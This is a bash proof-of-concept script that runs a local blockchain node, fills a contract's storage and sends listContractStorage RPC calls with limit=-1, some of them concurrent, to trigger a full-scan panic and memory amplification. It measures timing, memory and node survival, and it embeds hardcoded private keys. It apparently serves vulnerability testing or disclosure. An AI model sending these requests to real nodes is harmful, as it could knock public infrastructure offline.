#!/usr/bin/env bash
# Storage scan amplification: ListContractStorage limit=-1 vs limit=100 on a 10k-key contract.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iw --expiration 90 --gas_limit 4000000)
rm -rf /tmp/iw; mkdir -p /tmp/iw
sep() { echo; echo "===== $* ====="; }
rss() { awk '/VmRSS/{print $2}' /proc/"$(cat /tmp/node.pid)"/status 2>/dev/null; }
alive() { kill -0 "$(cat /tmp/node.pid)" 2>/dev/null && echo alive || echo dead; }

cat > /tmp/st2.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
  maxTxLimitTime: 200
db:
  ldbpath: storageT
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pT
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsT
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageT p2pT logsT; mkdir -p storageT p2pT logsT
(./bin/iserver -f /tmp/st2.yml > nodeT.log 2>&1 & echo $! > /tmp/node.pid)
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" account import producer000 "$PROD_KEY" 2>&1 | tail -1

sep "gas + ram"
"${IW[@]}" sys gas-pledge 1000 --account admin 2>&1 | tail -2
"${IW[@]}" sys ram-buy 5000000 --account admin 2>&1 | tail -2

sep "publish Fill"
OUT=$("${IW[@]}" publish scripts/fill.js scripts/fill.js.abi --account admin 2>&1)
CON=$(echo "$OUT" | grep -o 'Contract[1-9A-HJ-NP-Za-km-z]\{20,\}' | tail -1)
echo "CON=$CON"

sep "fill 5000 + 5000 + 5000 = 15k rows"
for n in 1 2 3; do
  timeout 120 "${IW[@]}" call "$CON" fillMap '["m", 5000, "admin"]' --account admin 2>&1 | grep -aE "statusCode|message|ERROR|out of gas|ram" | head -3
  sleep 1
done
# offset second batch by writing into different map key m2
timeout 120 "${IW[@]}" call "$CON" fillMap '["m2", 5000, "admin"]' --account admin 2>&1 | grep -aE "statusCode|message|ERROR|out of gas|ram" | head -3
sleep 1
timeout 120 "${IW[@]}" call "$CON" fillMap '["m3", 5000, "admin"]' --account admin 2>&1 | grep -aE "statusCode|message|ERROR|out of gas|ram" | head -3

sep "count rows visible via normal path (limit=100, prefix empty)"
curl -s -m 30 -X POST 127.0.0.1:30001/listContractStorage -d "{\"id\":\"$CON\",\"limit\":100,\"storageType\":1}" | jq -r '.datas|length'
sep "rss before $(rss) kB node=$(alive)"

sep "A: limit=100 baseline"
t0=$(date +%s%N); A=$(curl -s -m 60 -w '\nHTTP=%{http_code}' -X POST 127.0.0.1:30001/listContractStorage -d "{\"id\":\"$CON\",\"limit\":100,\"storageType\":1}"); t1=$(date +%s%N)
echo "ms=$(( (t1-t0)/1000000 )) count=$(echo "$A" | head -1 | jq -r '.datas|length' 2>/dev/null) http=$(echo "$A" | tail -1)"

sep "B: limit=-1 (panic after full scan)"
( for i in $(seq 1 60); do rss; sleep 0.05; done > /tmp/rssB.txt ) &
MON=$!
t0=$(date +%s%N); B=$(curl -s -m 60 -w '\nHTTP=%{http_code}' -X POST 127.0.0.1:30001/listContractStorage -d "{\"id\":\"$CON\",\"limit\":-1,\"storageType\":1}"); t1=$(date +%s%N)
kill $MON 2>/dev/null
echo "ms=$(( (t1-t0)/1000000 )) body=$B"
echo "peak_rss_during=$(sort -n /tmp/rssB.txt | tail -1) kB"
echo "rss_after=$(rss) kB node=$(alive)"

sep "C: 10 concurrent limit=-1"
t0=$(date +%s%N)
for i in $(seq 1 10); do curl -s -m 60 -X POST 127.0.0.1:30001/listContractStorage -d "{\"id\":\"$CON\",\"limit\":-1,\"storageType\":1}" -o /tmp/c$i.out & done
wait
t1=$(date +%s%N)
echo "total_ms=$(( (t1-t0)/1000000 )) sample=$(head -c 120 /tmp/c1.out)"
echo "rss_after=$(rss) kB node=$(alive)"

sep "D: is the node still serving normal queries?"
curl -s -m 10 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | head -c 200; echo
sep "log tail"
grep -i "panic\|slice bounds" nodeT.log | head -5
tail -3 nodeT.log
